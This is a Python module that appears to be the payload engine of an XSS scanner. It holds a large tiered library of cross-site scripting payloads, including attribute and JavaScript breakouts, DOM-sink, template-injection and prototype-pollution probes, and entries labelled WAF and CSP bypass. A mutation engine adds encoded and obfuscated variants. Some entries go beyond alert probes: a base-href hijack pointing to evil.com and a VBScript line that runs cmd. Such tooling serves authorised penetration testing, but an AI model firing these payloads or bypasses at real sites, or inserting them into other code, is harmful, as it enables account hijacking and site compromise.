"""
payload_engine.py - XSS Payload Library and Mutation Engine

Provides a progressive payload system scaled to scan levels (1-3),
with built-in mutation, encoding, and context-aware payload selection.
"""

import random
import string
import html
import urllib.parse
import base64
import re
from enum import Enum
from dataclasses import dataclass, field
from typing import List, Optional


class PayloadCategory(str, Enum):
    HTML = "html"
    ATTRIBUTE = "attribute"
    JAVASCRIPT = "javascript"
    URL = "url"
    DOM = "dom"
    POLYGLOT = "polyglot"


class InjectionContext(str, Enum):
    HTML_BODY = "html_body"
    HTML_ATTRIBUTE = "html_attribute"
    JS_STRING = "js_string"
    JS_CODE = "js_code"
    URL_PARAM = "url_param"
    CSS = "css"
    JSON_VALUE = "json_value"
    UNKNOWN = "unknown"


@dataclass
class Payload:
    template: str           # Template with {token} placeholder
    category: PayloadCategory
    level: int              # Minimum scan level required
    token: str = ""         # Unique random token (filled at generation)
    rendered: str = ""      # Final rendered payload with token
    description: str = ""
    context_hints: List[InjectionContext] = field(default_factory=list)

    def render(self, token: str) -> "Payload":
        """Create a copy of this payload with the given token substituted."""
        rendered = self.template.replace("{token}", token)
        return Payload(
            template=self.template,
            category=self.category,
            level=self.level,
            token=token,
            rendered=rendered,
            description=self.description,
            context_hints=self.context_hints,
        )


def generate_token(length: int = 8) -> str:
    """Generate a unique random alphanumeric token for payload tracking."""
    chars = string.ascii_lowercase + string.digits
    return "xss_" + "".join(random.choices(chars, k=length))


# ---------------------------------------------------------------------------
# RAW PAYLOAD TEMPLATES
# ---------------------------------------------------------------------------
# {token} is replaced at scan time with a unique random value so that
# reflections can be tracked with certainty.

_L1_PAYLOADS: List[dict] = [
    # Basic script injection
    {"t": '<script>alert("{token}")</script>', "cat": PayloadCategory.HTML, "desc": "Basic script tag"},
    {"t": '<script>alert(`{token}`)</script>', "cat": PayloadCategory.HTML, "desc": "Script tag with backtick"},
    {"t": "<script>alert('{token}')</script>", "cat": PayloadCategory.HTML, "desc": "Script tag single quote"},
    {"t": '<SCRIPT>alert("{token}")</SCRIPT>', "cat": PayloadCategory.HTML, "desc": "Uppercase SCRIPT"},
    {"t": '<Script>alert("{token}")</Script>', "cat": PayloadCategory.HTML, "desc": "Mixed case Script"},
    # Event handler attributes
    {"t": '<img src=x onerror=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "img onerror"},
    {"t": "<img src=x onerror=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "img onerror single quote"},
    {"t": '<svg onload=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "svg onload"},
    {"t": "<svg onload=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "svg onload single quote"},
    {"t": '<body onload=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "body onload"},
    {"t": '<input autofocus onfocus=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "input onfocus autofocus"},
    {"t": '<select autofocus onfocus=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "select onfocus"},
    {"t": '<textarea autofocus onfocus=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "textarea onfocus"},
    {"t": '<details open ontoggle=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "details ontoggle"},
    {"t": '<video src=x onerror=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "video onerror"},
    {"t": '<audio src=x onerror=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "audio onerror"},
    {"t": '<iframe src=javascript:alert("{token}")>', "cat": PayloadCategory.HTML, "desc": "iframe javascript URI"},
    {"t": "<a href=javascript:alert('{token}')>click</a>", "cat": PayloadCategory.URL, "desc": "anchor javascript URI"},
    # Attribute break-out
    {"t": '"><script>alert("{token}")</script>', "cat": PayloadCategory.ATTRIBUTE, "desc": "Attribute breakout dquote"},
    {"t": "'><script>alert('{token}')</script>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Attribute breakout squote"},
    {"t": '"><img src=x onerror=alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "Attr breakout img"},
    {"t": "'><svg onload=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Attr breakout svg"},
    # JS context breakout
    {"t": "';alert('{token}');//", "cat": PayloadCategory.JAVASCRIPT, "desc": "JS squote break"},
    {"t": '";alert("{token}");//', "cat": PayloadCategory.JAVASCRIPT, "desc": "JS dquote break"},
    {"t": "`;alert(`{token}`);//", "cat": PayloadCategory.JAVASCRIPT, "desc": "JS template literal break"},
    {"t": "</script><script>alert('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Script close + new"},
    # Misc basic
    {"t": '<object data=javascript:alert("{token}")>', "cat": PayloadCategory.HTML, "desc": "object data javascript"},
    {"t": '<embed src=javascript:alert("{token}")>', "cat": PayloadCategory.HTML, "desc": "embed src javascript"},
    {"t": "<marquee onstart=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "marquee onstart"},
    {"t": "<isindex action=javascript:alert('{token}') type=image>", "cat": PayloadCategory.HTML, "desc": "isindex action"},
    {"t": '<form><button formaction=javascript:alert("{token}")>click</button></form>', "cat": PayloadCategory.HTML, "desc": "button formaction"},
    # More event handlers
    {"t": "<div onmouseover=\"alert('{token}')\">hover</div>", "cat": PayloadCategory.ATTRIBUTE, "desc": "div onmouseover"},
    {"t": "<div onclick=\"alert('{token}')\">click</div>", "cat": PayloadCategory.ATTRIBUTE, "desc": "div onclick"},
    {"t": '<img src="x" onerror="alert(\'{token}\')">', "cat": PayloadCategory.ATTRIBUTE, "desc": "img onerror escaped quote"},
    {"t": "<svg><script>alert('{token}')</script></svg>", "cat": PayloadCategory.HTML, "desc": "svg script"},
    {"t": "<math><maction actiontype=statusline href=javascript:alert('{token}')>CLICK</maction></math>", "cat": PayloadCategory.HTML, "desc": "math maction"},
    # URL-based
    {"t": "javascript:alert('{token}')", "cat": PayloadCategory.URL, "desc": "javascript URI bare"},
    {"t": "javascript:alert(\"{token}\")", "cat": PayloadCategory.URL, "desc": "javascript URI dquote"},
    # Additional basics
    {"t": '<img src="javascript:alert(\'{token}\')">', "cat": PayloadCategory.ATTRIBUTE, "desc": "img src javascript"},
    {"t": '<link rel=stylesheet href=javascript:alert("{token}")>', "cat": PayloadCategory.HTML, "desc": "link href javascript"},
    {"t": "<table background=javascript:alert('{token}')>", "cat": PayloadCategory.HTML, "desc": "table background"},
    {"t": "<td background=javascript:alert('{token}')>", "cat": PayloadCategory.HTML, "desc": "td background"},
    {"t": "<div style=\"background:url(javascript:alert('{token}'))\">", "cat": PayloadCategory.ATTRIBUTE, "desc": "div style background url"},
    {"t": "<style>body{background:url(javascript:alert('{token}'))}</style>", "cat": PayloadCategory.HTML, "desc": "style body background"},
    {"t": "<img dynsrc=javascript:alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "img dynsrc IE"},
    {"t": "<img lowsrc=javascript:alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "img lowsrc IE"},
    # null-byte tricks (common in older parsers)
    {"t": '<img src=\x00javascript:alert("{token}")>', "cat": PayloadCategory.ATTRIBUTE, "desc": "null byte img src"},
    # html entities in attribute
    {"t": '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(\'{token}\')">x</a>', "cat": PayloadCategory.URL, "desc": "HTML entity JS href"},
    # Script tag variations
    {"t": "<scr<script>ipt>alert('{token}')</scr</script>ipt>", "cat": PayloadCategory.HTML, "desc": "Nested script tag trick"},
    {"t": "<<SCRIPT>alert('{token}')//<</SCRIPT>", "cat": PayloadCategory.HTML, "desc": "Double angle bracket script"},
    {"t": '<script/src="data:,alert(\'{token}\')"></script>', "cat": PayloadCategory.HTML, "desc": "script data URI"},
    # fromCharCode
    {"t": "<script>eval(String.fromCharCode(97,108,101,114,116,40,39,{token},39,41))</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "fromCharCode eval"},
]

_L2_EXTRA_PAYLOADS: List[dict] = [
    # URL-encoded payloads
    {"t": '%3Cscript%3Ealert("{token}")%3C/script%3E', "cat": PayloadCategory.HTML, "desc": "URL encoded script"},
    {"t": "%3Cimg+src%3Dx+onerror%3Dalert('{token}')%3E", "cat": PayloadCategory.ATTRIBUTE, "desc": "URL encoded img"},
    {"t": "&#x3C;script&#x3E;alert('{token}')&#x3C;/script&#x3E;", "cat": PayloadCategory.HTML, "desc": "Hex entity script"},
    {"t": "&lt;script&gt;alert('{token}')&lt;/script&gt;", "cat": PayloadCategory.HTML, "desc": "HTML entity script (reflected decode check)"},
    # Double URL encoding
    {"t": "%253Cscript%253Ealert('{token}')%253C/script%253E", "cat": PayloadCategory.HTML, "desc": "Double URL encoded script"},
    # Attribute injection without quotes
    {"t": "<svg/onload=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "svg no space onload"},
    {"t": "<img/src=x/onerror=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "img slash delimited"},
    {"t": "<svg\tonload=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "svg tab onload"},
    {"t": "<svg\nonload=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "svg newline onload"},
    {"t": "<svg\ronload=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "svg CR onload"},
    # Context-breaking in attribute values
    {"t": '" onmouseover="alert(\'{token}\')" x="', "cat": PayloadCategory.ATTRIBUTE, "desc": "Attr injection onmouseover"},
    {"t": "' onmouseover='alert(\"{token}\")' x='", "cat": PayloadCategory.ATTRIBUTE, "desc": "Attr injection squote onmouseover"},
    {"t": '" onfocus="alert(\'{token}\')" autofocus x="', "cat": PayloadCategory.ATTRIBUTE, "desc": "Attr onfocus autofocus"},
    {"t": "' onclick='alert(\"{token}\")' x='", "cat": PayloadCategory.ATTRIBUTE, "desc": "Attr onclick squote"},
    # JS string break
    {"t": "\\';alert('{token}');//", "cat": PayloadCategory.JAVASCRIPT, "desc": "JS escaped backslash squote"},
    {"t": "\\x3Cscript\\x3Ealert('{token}')\\x3C/script\\x3E", "cat": PayloadCategory.JAVASCRIPT, "desc": "JS hex escape script"},
    {"t": "\\u003Cscript\\u003Ealert('{token}')\\u003C/script\\u003E", "cat": PayloadCategory.JAVASCRIPT, "desc": "JS unicode escape script"},
    # Template literal injection
    {"t": "${alert('{token}')}", "cat": PayloadCategory.JAVASCRIPT, "desc": "Template literal expression"},
    {"t": "`${alert('{token}')}`", "cat": PayloadCategory.JAVASCRIPT, "desc": "Template literal wrapped"},
    # Angular/framework injections
    {"t": "{{constructor.constructor(\"alert('{token}')\")()}}", "cat": PayloadCategory.HTML, "desc": "Angular template injection"},
    {"t": "{{7*7}}", "cat": PayloadCategory.HTML, "desc": "Template injection probe (non-exec)"},
    # SVG namespace tricks
    {"t": '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(\'{token}\')">', "cat": PayloadCategory.HTML, "desc": "SVG with xmlns"},
    {"t": '<svg><animate onbegin=alert("{token}") attributeName=x></svg>', "cat": PayloadCategory.HTML, "desc": "SVG animate onbegin"},
    {"t": '<svg><set attributename=x onend=alert("{token}") dur=1s></svg>', "cat": PayloadCategory.HTML, "desc": "SVG set onend"},
    {"t": '<svg><a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(\'{token}\')"><rect width=100 height=100/></a></svg>', "cat": PayloadCategory.HTML, "desc": "SVG xlink href"},
    # HTML5 event handlers
    {"t": "<video autoplay onplay=alert('{token}')><source src=x></video>", "cat": PayloadCategory.ATTRIBUTE, "desc": "video onplay"},
    {"t": "<video controls onvolumechange=alert('{token}')><source src=1></video>", "cat": PayloadCategory.ATTRIBUTE, "desc": "video onvolumechange"},
    {"t": "<form id=x><output for=x onforminput=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "output onforminput"},
    {"t": "<keygen autofocus onfocus=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "keygen onfocus"},
    {"t": "<menuitem label=x onclick=alert('{token}')>", "cat": PayloadCategory.HTML, "desc": "menuitem onclick"},
    # CSS expression (IE)
    {"t": "<div style=\"width:expression(alert('{token}'))\">", "cat": PayloadCategory.ATTRIBUTE, "desc": "IE CSS expression"},
    {"t": "<style>@import 'javascript:alert(\"{token}\")';</style>", "cat": PayloadCategory.HTML, "desc": "CSS import javascript"},
    # Data URI
    {"t": '<iframe src="data:text/html,<script>alert(\'{token}\')</script>"></iframe>', "cat": PayloadCategory.HTML, "desc": "iframe data URI"},
    {"t": "<object data=\"data:text/html,<script>alert('{token}')</script>\"></object>", "cat": PayloadCategory.HTML, "desc": "object data URI"},
    # Base64 data URI
    {"t": '<iframe src="data:text/html;base64,{b64_token}"></iframe>', "cat": PayloadCategory.HTML, "desc": "iframe base64 data URI"},
    # Mutation XSS (mXSS)
    {"t": "<noscript><p title=\"</noscript><img src=x onerror=alert('{token}')\">", "cat": PayloadCategory.HTML, "desc": "mXSS noscript"},
    {"t": "<listing><img src=x onerror=alert('{token}')></listing>", "cat": PayloadCategory.HTML, "desc": "listing tag mXSS"},
    # Comment injection
    {"t": "-->alert('{token}')<!--", "cat": PayloadCategory.HTML, "desc": "Comment breakout"},
    {"t": "--><script>alert('{token}')</script><!--", "cat": PayloadCategory.HTML, "desc": "Comment breakout script"},
    # srcdoc attribute
    {"t": '<iframe srcdoc="<script>alert(\'{token}\')</script>"></iframe>', "cat": PayloadCategory.HTML, "desc": "iframe srcdoc"},
    # Event handler without quotes
    {"t": "<svg onload=&#97;&#108;&#101;&#114;&#116;('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "HTML entity event handler value"},
    # Polyglot-lite
    {"t": "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('{token}') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('{token}')//\\x3e>", "cat": PayloadCategory.POLYGLOT, "desc": "Polyglot lite"},
    # Encoding variations
    {"t": "&#60;script&#62;alert('{token}')&#60;/script&#62;", "cat": PayloadCategory.HTML, "desc": "Decimal entity script"},
    {"t": "&#x003C;script&#x003E;alert('{token}')&#x003C;/script&#x003E;", "cat": PayloadCategory.HTML, "desc": "Hex entity padded script"},
    # additional L2
    {"t": '<img src=x:alert("{token}") onerror=eval(src)>', "cat": PayloadCategory.ATTRIBUTE, "desc": "img src eval trick"},
    {"t": "<script>window['ale'+'rt']('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "String concat window property"},
    {"t": "<script>window[`${'ale'}${'rt'}`]('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Template literal concat"},
    {"t": "<script>(alert)('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Parenthesized alert"},
    {"t": "<script>a=alert;a('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Alert alias"},
    {"t": "<script>top['al'+'ert']('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Top property concat"},
    {"t": "<script>[].constructor.constructor('alert(\"{token}\")')();</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Constructor chain"},
]

_L3_EXTRA_PAYLOADS: List[dict] = [
    # --- Full polyglots ---
    {"t": "';alert('{token}');//\"><img src=x onerror=alert('{token}')><svg onload=alert('{token}')>", "cat": PayloadCategory.POLYGLOT, "desc": "Multi-context polyglot"},
    {"t": "\"><svg/onload=alert('{token}')//", "cat": PayloadCategory.POLYGLOT, "desc": "Attr/HTML polyglot"},
    {"t": "javascript:/*--></title></style></textarea></script></xmp><svg/id=alert/onload=eval(id)>", "cat": PayloadCategory.POLYGLOT, "desc": "DOM clobber polyglot"},
    # --- DOM XSS sinks ---
    {"t": "<img src=x onerror=\"document.body.innerHTML='<script>alert(\\'{token}\\')<\\/script>'\">", "cat": PayloadCategory.DOM, "desc": "DOM innerHTML injection"},
    {"t": "<img src=x onerror=\"eval('ale'+'rt(\\'{token}\\')')\">", "cat": PayloadCategory.DOM, "desc": "DOM eval concat"},
    {"t": "<img src=x onerror=\"setTimeout('alert(\\'{token}\\')',100)\">", "cat": PayloadCategory.DOM, "desc": "DOM setTimeout"},
    {"t": "<img src=x onerror=\"setInterval('alert(\\'{token}\\')',1000)\">", "cat": PayloadCategory.DOM, "desc": "DOM setInterval"},
    {"t": "<img src=x onerror=\"document.write('<script>alert(\\'{token}\\')<\\/script>')\">", "cat": PayloadCategory.DOM, "desc": "DOM document.write"},
    {"t": "<script>document.getElementById('x').innerHTML='<img src=x onerror=alert(\\'{token}\\')>'</script>", "cat": PayloadCategory.DOM, "desc": "getElementById innerHTML"},
    # --- WAF bypass ---
    {"t": "<Img SrC=x OnErRoR=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Random case img onerror"},
    {"t": "<img src=x onerror=\nalert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Newline in event handler"},
    {"t": "<img src=x onerror=\talert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Tab in event handler"},
    {"t": "<img src=x onerror=&#097;lert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Entity in handler value"},
    {"t": "<svg/onload=&#x61;&#x6c;&#x65;&#x72;&#x74;('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Full hex entity alert"},
    {"t": "<script>\\u0061lert('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Unicode escape in identifier"},
    {"t": "<script>ale\\u0072t('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Unicode mid-identifier"},
    {"t": "<script>\\141lert('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Octal escape identifier"},
    # --- Prototype pollution ---
    {"t": "__proto__[onerror]=alert('{token}')", "cat": PayloadCategory.JAVASCRIPT, "desc": "Prototype pollution onerror"},
    {"t": "constructor[prototype][onerror]=alert('{token}')", "cat": PayloadCategory.JAVASCRIPT, "desc": "Constructor prototype pollution"},
    # --- Delayed / async execution ---
    {"t": "<script>setTimeout(function(){{alert('{token}')}},2000)</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "setTimeout delayed"},
    {"t": "<img src=x onerror=\"window.onload=function(){{alert('{token}')}}\">", "cat": PayloadCategory.ATTRIBUTE, "desc": "window.onload deferred"},
    {"t": "<script>requestAnimationFrame(function(){{alert('{token}')}})</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "rAF execution"},
    # --- CSP bypass attempts ---
    {"t": "<script nonce='INJECT'>alert('{token}')</script>", "cat": PayloadCategory.HTML, "desc": "Nonce injection attempt"},
    {"t": "<base href='//evil.com/'>", "cat": PayloadCategory.HTML, "desc": "Base href hijack"},
    {"t": "<script src='//cdnjs.cloudflare.com/ajax/libs/prototype/1.7.2/prototype.js'></script><script>alert('{token}')</script>", "cat": PayloadCategory.HTML, "desc": "CDN-allowed src CSP bypass"},
    # --- Less common tags ---
    {"t": "<xss onafterprint=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Custom tag onafterprint"},
    {"t": "<xss id=x tabindex=1 onfocusin=alert('{token}')></xss>", "cat": PayloadCategory.ATTRIBUTE, "desc": "Custom tag onfocusin"},
    {"t": "<frameset><frame src=javascript:alert('{token}')></frameset>", "cat": PayloadCategory.HTML, "desc": "frameset frame"},
    {"t": "<noframes><img src=x onerror=alert('{token}')></noframes>", "cat": PayloadCategory.HTML, "desc": "noframes img"},
    {"t": "<plaintext><img src=x onerror=alert('{token}')>", "cat": PayloadCategory.HTML, "desc": "plaintext breakout"},
    # --- Execution via import ---
    {"t": "<script>import('data:text/javascript,alert(\"{token}\")')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Dynamic import data URI"},
    # --- srcdoc nested ---
    {"t": '<iframe srcdoc="&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;alert(\'%s\')&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;">'.replace("%s", "{token}"), "cat": PayloadCategory.HTML, "desc": "iframe srcdoc entity encoded"},
    # --- VBScript (IE legacy) ---
    {"t": "<img src=x:vbs><script language=vbs>createobject(\"wscript.shell\").run\"cmd\"</script>", "cat": PayloadCategory.HTML, "desc": "VBScript IE legacy"},
    # --- Mutation / parser confusion ---
    {"t": "<p/onclick=alert('{token}')>click</p>", "cat": PayloadCategory.ATTRIBUTE, "desc": "p onclick slash"},
    {"t": "<a onmouseover=\"alert('{token}')\">xxs link</a>", "cat": PayloadCategory.ATTRIBUTE, "desc": "anchor onmouseover"},
    {"t": "<div id=\"{token}\" onmouseover=\"document.getElementById('{token}').style.display='none'\">hover</div>", "cat": PayloadCategory.ATTRIBUTE, "desc": "DOM clobber via id"},
    # --- Hash-based DOM XSS ---
    {"t": "#{token}</title><img src=x onerror=alert('{token}')>", "cat": PayloadCategory.DOM, "desc": "Hash fragment injection"},
    # --- JSON breakout ---
    {"t": '","xss":"<img src=x onerror=alert(\'{token}\')>","x":"', "cat": PayloadCategory.JAVASCRIPT, "desc": "JSON value breakout"},
    {"t": '\\"}},{"xss":"<script>alert(\'{token}\')</script>', "cat": PayloadCategory.JAVASCRIPT, "desc": "JSON object breakout"},
    # --- More obfuscation ---
    {"t": "<script>Function('ale'+'rt(\"{token}\")')();</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Function constructor concat"},
    {"t": "<script>(new Function('alert(\"{token}\")'))()</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "new Function()"},
    {"t": "<script>Reflect.apply(alert,null,['{token}'])</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Reflect.apply"},
    {"t": "<script>Proxy.revocable(alert,{}).proxy('{token}')</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Proxy alert"},
    {"t": "<script>queueMicrotask(()=>alert('{token}'))</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "queueMicrotask"},
    {"t": "<script>Promise.resolve().then(()=>alert('{token}'))</script>", "cat": PayloadCategory.JAVASCRIPT, "desc": "Promise.resolve then"},
    # --- HTML injection for DOM XSS ---
    {"t": "<img src=x onerror=location='javascript:alert(\"{token}\")'> ", "cat": PayloadCategory.DOM, "desc": "location redirect javascript"},
    {"t": "<a href='#' onclick='location=\"javascript:alert(\\'{token}\\')\"'>click</a>", "cat": PayloadCategory.DOM, "desc": "location string assignment"},
    # --- event-based ---
    {"t": "<body onpageshow=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "body onpageshow"},
    {"t": "<body onhashchange=alert('{token}')><a href=#x>click</a>", "cat": PayloadCategory.ATTRIBUTE, "desc": "body onhashchange"},
    {"t": "<body onpopstate=alert('{token}')>", "cat": PayloadCategory.ATTRIBUTE, "desc": "body onpopstate"},
]


def _build_b64_payload(token: str) -> str:
    """Generate a base64-encoded iframe payload."""
    inner = f"<script>alert('{token}')</script>"
    encoded = base64.b64encode(inner.encode()).decode()
    return f'<iframe src="data:text/html;base64,{encoded}"></iframe>'


class PayloadEngine:
    """
    Manages payload generation, selection, and mutation for XSS testing.
    """

    def __init__(self, level: int = 1):
        self.level = max(1, min(3, level))
        self._payloads: List[Payload] = self._build_library()

    def _build_library(self) -> List[Payload]:
        payloads = []

        for d in _L1_PAYLOADS:
            payloads.append(Payload(
                template=d["t"],
                category=d["cat"],
                level=1,
                description=d.get("desc", ""),
            ))

        if self.level >= 2:
            for d in _L2_EXTRA_PAYLOADS:
                payloads.append(Payload(
                    template=d["t"],
                    category=d["cat"],
                    level=2,
                    description=d.get("desc", ""),
                ))

        if self.level >= 3:
            for d in _L3_EXTRA_PAYLOADS:
                payloads.append(Payload(
                    template=d["t"],
                    category=d["cat"],
                    level=3,
                    description=d.get("desc", ""),
                ))

        return payloads

    def get_payloads(
        self,
        context: Optional[InjectionContext] = None,
        category: Optional[PayloadCategory] = None,
    ) -> List[Payload]:
        """
        Return rendered payloads filtered by context/category,
        each with a unique token substituted.
        """
        filtered = [p for p in self._payloads if p.level <= self.level]

        if category:
            filtered = [p for p in filtered if p.category == category]

        if context:
            # Prefer payloads appropriate for the detected context
            context_filtered = [
                p for p in filtered
                if not p.context_hints or context in p.context_hints
            ]
            if context_filtered:
                filtered = context_filtered

        rendered = []
        for p in filtered:
            token = generate_token()
            if "{b64_token}" in p.template:
                # Special base64 payload
                rendered_str = _build_b64_payload(token)
                rendered.append(Payload(
                    template=p.template,
                    category=p.category,
                    level=p.level,
                    token=token,
                    rendered=rendered_str,
                    description=p.description,
                ))
            else:
                rendered.append(p.render(token))

        return rendered

    def get_context_payloads(self, context: InjectionContext) -> List[Payload]:
        """Return payloads most appropriate for a specific injection context."""
        context_map = {
            InjectionContext.HTML_BODY: [PayloadCategory.HTML, PayloadCategory.POLYGLOT],
            InjectionContext.HTML_ATTRIBUTE: [PayloadCategory.ATTRIBUTE, PayloadCategory.POLYGLOT],
            InjectionContext.JS_STRING: [PayloadCategory.JAVASCRIPT],
            InjectionContext.JS_CODE: [PayloadCategory.JAVASCRIPT, PayloadCategory.DOM],
            InjectionContext.URL_PARAM: [PayloadCategory.URL, PayloadCategory.HTML],
            InjectionContext.JSON_VALUE: [PayloadCategory.JAVASCRIPT],
        }
        preferred_cats = context_map.get(context, list(PayloadCategory))
        result = []
        for cat in preferred_cats:
            result.extend(self.get_payloads(context=context, category=cat))
        # De-dup by template
        seen = set()
        unique = []
        for p in result:
            if p.template not in seen:
                seen.add(p.template)
                unique.append(p)
        return unique

    # -----------------------------------------------------------------------
    # Mutation engine
    # -----------------------------------------------------------------------

    def mutate(self, payload: Payload) -> List[Payload]:
        """Apply mutation techniques to a payload, returning variants."""
        mutations = []
        base = payload.rendered or payload.template

        # 1. URL encode
        mutations.append(self._make_variant(payload, urllib.parse.quote(base), "url_encoded"))

        # 2. Double URL encode
        mutations.append(self._make_variant(payload, urllib.parse.quote(urllib.parse.quote(base)), "double_url_encoded"))

        # 3. HTML entity encode < and >
        mutations.append(self._make_variant(payload, html.escape(base), "html_entity_escaped"))

        # 4. Mixed case script tag (if applicable)
        if "<script>" in base.lower():
            cased = re.sub(r"<script>", "<ScRiPt>", base, flags=re.IGNORECASE)
            cased = re.sub(r"</script>", "</ScRiPt>", cased, flags=re.IGNORECASE)
            mutations.append(self._make_variant(payload, cased, "mixed_case_script"))

        # 5. Null byte insertion
        if "<" in base:
            nulled = base.replace("<", "<\x00")
            mutations.append(self._make_variant(payload, nulled, "null_byte"))

        # 6. Tab character insertion in tags
        tabbed = re.sub(r"(onerror|onload|onclick|onfocus)=", lambda m: m.group(0).replace("=", "\t="), base)
        if tabbed != base:
            mutations.append(self._make_variant(payload, tabbed, "tab_insertion"))

        # 7. charcode obfuscation for alert
        if "alert(" in base:
            charcode_alert = "eval(String.fromCharCode(97,108,101,114,116))"
            obf = base.replace("alert", charcode_alert)
            mutations.append(self._make_variant(payload, obf, "charcode_obfuscation"))

        return [m for m in mutations if m.rendered != base]

    def _make_variant(self, original: Payload, rendered: str, suffix: str) -> Payload:
        return Payload(
            template=original.template,
            category=original.category,
            level=original.level,
            token=original.token,
            rendered=rendered,
            description=f"{original.description} [{suffix}]",
        )

    def count(self) -> int:
        return len(self._payloads)
